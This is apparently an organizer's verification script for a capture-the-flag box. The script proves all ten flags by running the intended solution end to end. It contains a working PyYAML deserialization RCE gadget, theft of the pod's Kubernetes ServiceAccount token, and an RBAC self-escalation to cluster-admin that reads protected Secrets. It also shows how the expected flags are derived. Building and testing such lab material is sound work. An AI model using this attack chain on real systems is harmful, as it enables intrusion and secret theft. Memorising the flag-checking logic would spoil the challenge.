#!/usr/bin/env bash
# verify.sh — proves all 10 flags end-to-end against the freshly
# provisioned VM, the same way a player would: a genuine PyYAML
# `!!python/object/apply:` deserialization RCE against the published
# cluster-tools service, then the stolen pod ServiceAccount token used
# against the real in-VM Kubernetes API -- first to read the one
# "recon" Secret the narrow RBAC grant actually allows, then to abuse
# that same grant's `create` on rolebindings + `bind` on clusterroles
# to self-escalate to cluster-admin (scoped to this instance's own
# namespace) and read the 4 "vault" Secrets that only becomes possible
# after that escalation. Every step past the initial RCE is a plain
# HTTP POST to the published port -- there's no player-facing SSH
# foothold on this box at all, exactly as the real thing works.
set -euo pipefail
cd "$(dirname "$0")/.."

RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
WEB_PORT=5090
BASE="http://127.0.0.1:$WEB_PORT"

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'cloudbreak-god-clusterbreak:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

# Builds a genuine `!!python/object/apply:subprocess.check_output`
# YAML gadget -- the real PyYAML misuse this box's own /api/preview
# endpoint is vulnerable to (yaml.load(..., Loader=yaml.Loader), the
# full non-safe loader). json.dumps() is used to quote the command
# text because a JSON string literal is also a valid YAML
# double-quoted flow scalar, so this handles arbitrary quoting/
# escaping correctly with no guesswork.
build_payload() {
    python3 -c "
import json, sys
cmd = sys.argv[1]
print('!!python/object/apply:subprocess.check_output')
print('- - /bin/sh')
print('  - -c')
print('  - ' + json.dumps(cmd))
" "$1"
}

# POSTs the gadget and returns the raw JSON response -- the command's
# own stdout appears inside a Python bytes repr (the box's own
# `repr(parsed)`), so callers grep the exact flag pattern out of it
# rather than trying to unescape the repr.
rce() {
    local cmd="$1"
    curl -s -X POST --data-binary "$(build_payload "$cmd")" "$BASE/api/preview"
}

# Every step that needs the stolen ServiceAccount token re-reads it
# from disk inline -- each rce() call is a fresh subprocess with no
# state carried over from the last one, same as reading it fresh
# every time a real attacker's one-shot RCE primitive would.
TOKEN_NS_PREFIX='TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token); NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace);'

echo "== Flag 1-3: cluster-tools' own locally-served pages =="
F1=$(curl -s "$BASE/" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 1 "$F1"
F2=$(curl -s "$BASE/docs" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 2 "$F2"
F3=$(curl -s "$BASE/about" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 3 "$F3"

echo "== Flag 4: the verbose parse error itself (malformed YAML), which also =="
echo "== leaks that this is the full yaml.Loader, not SafeLoader =="
BAD_RESP=$(curl -s -X POST --data 'not-a-real-yaml-doc: [' "$BASE/api/preview")
F4=$(echo "$BAD_RESP" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 4 "$F4"
echo "$BAD_RESP" | grep -qi 'yaml.Loader' || { echo "verbose error didn't leak the expected hint" >&2; exit 1; }

echo "== Flag 5: THE real RCE -- a genuine python/object/apply gadget reading this =="
echo "== box's own local proof file =="
F5=$(rce 'cat /opt/app/data/rce-proof.txt' | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 5 "$F5"

echo "== Confirming the stolen ServiceAccount token is genuinely narrow -- listing =="
echo "== all namespace secrets (never granted) must be denied =="
LIST_DENIED=$(rce "$TOKEN_NS_PREFIX curl -sk -H \"Authorization: Bearer \$TOKEN\" https://kubernetes.default.svc/api/v1/namespaces/\$NS/secrets")
echo "$LIST_DENIED" | grep -qi '"code":[ ]*403\|Forbidden' || { echo "listing all secrets wasn't denied -- the RBAC grant isn't actually narrow: $LIST_DENIED" >&2; exit 1; }

echo "== Confirming a vault Secret is unreadable BEFORE the escalation =="
PREMATURE_DENIED=$(rce "$TOKEN_NS_PREFIX curl -sk -H \"Authorization: Bearer \$TOKEN\" https://kubernetes.default.svc/api/v1/namespaces/\$NS/secrets/nimbus-god-vault-1")
echo "$PREMATURE_DENIED" | grep -qi '"code":[ ]*403\|Forbidden' || { echo "a vault secret was readable before escalation -- the chain isn't real: $PREMATURE_DENIED" >&2; exit 1; }

echo "== Flag 6: real k8s API access -- the stolen token reads the one Secret this =="
echo "== box's narrow RBAC grant actually allows outright =="
RECON_CMD="$TOKEN_NS_PREFIX curl -sk -H \"Authorization: Bearer \$TOKEN\" https://kubernetes.default.svc/api/v1/namespaces/\$NS/secrets/nimbus-ops-canary | python3 -c \"import sys,json,base64; d=json.load(sys.stdin); print(base64.b64decode(d['data']['value']).decode())\""
F6=$(rce "$RECON_CMD" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 6 "$F6"

echo "== THE escalation: abusing the narrow grant's own create-rolebinding + =="
echo "== bind-clusterrole rights to bind this SAME ServiceAccount to the built-in =="
echo "== cluster-admin ClusterRole, scoped to this namespace only =="
ESCALATE_CMD="$TOKEN_NS_PREFIX curl -sk -X POST -H \"Authorization: Bearer \$TOKEN\" -H 'Content-Type: application/json' -d \"{\\\"apiVersion\\\":\\\"rbac.authorization.k8s.io/v1\\\",\\\"kind\\\":\\\"RoleBinding\\\",\\\"metadata\\\":{\\\"name\\\":\\\"pwn-cluster-admin\\\"},\\\"roleRef\\\":{\\\"apiGroup\\\":\\\"rbac.authorization.k8s.io\\\",\\\"kind\\\":\\\"ClusterRole\\\",\\\"name\\\":\\\"cluster-admin\\\"},\\\"subjects\\\":[{\\\"kind\\\":\\\"ServiceAccount\\\",\\\"name\\\":\\\"default\\\",\\\"namespace\\\":\\\"\$NS\\\"}]}\" https://kubernetes.default.svc/apis/rbac.authorization.k8s.io/v1/namespaces/\$NS/rolebindings"
ESCALATE_RESP=$(rce "$ESCALATE_CMD")
echo "$ESCALATE_RESP" | grep -q 'pwn-cluster-admin' || { echo "the self-escalation RoleBinding was not created: $ESCALATE_RESP" >&2; exit 1; }
echo "RoleBinding created -- the stolen token is now effectively cluster-admin in this namespace."

echo "== Giving the new RBAC grant a moment to propagate =="
sleep 3

echo "== Flags 7-10: the 4 'vault' Secrets, readable ONLY now that the escalation =="
echo "== has actually happened -- the same stolen token as every call above, now =="
echo "== with vastly wider effective rights (RBAC checks are evaluated per-request, =="
echo "== the bearer token itself never changed) =="
VAULT_CMD="$TOKEN_NS_PREFIX for s in nimbus-god-vault-1 nimbus-god-vault-2 nimbus-god-vault-3 nimbus-god-vault-4; do curl -sk -H \"Authorization: Bearer \$TOKEN\" https://kubernetes.default.svc/api/v1/namespaces/\$NS/secrets/\$s | python3 -c \"import sys,json,base64; d=json.load(sys.stdin); print(base64.b64decode(d['data']['value']).decode())\"; done"
VAULT_OUT=$(rce "$VAULT_CMD")
VAULT_FLAGS=($(echo "$VAULT_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}'))
[ "${#VAULT_FLAGS[@]}" -eq 4 ] || { echo "expected 4 vault flags, got ${#VAULT_FLAGS[@]}: $VAULT_OUT" >&2; exit 1; }
check 7 "${VAULT_FLAGS[0]}"
check 8 "${VAULT_FLAGS[1]}"
check 9 "${VAULT_FLAGS[2]}"
check 10 "${VAULT_FLAGS[3]}"

echo
echo "All 10 flags verified end-to-end."
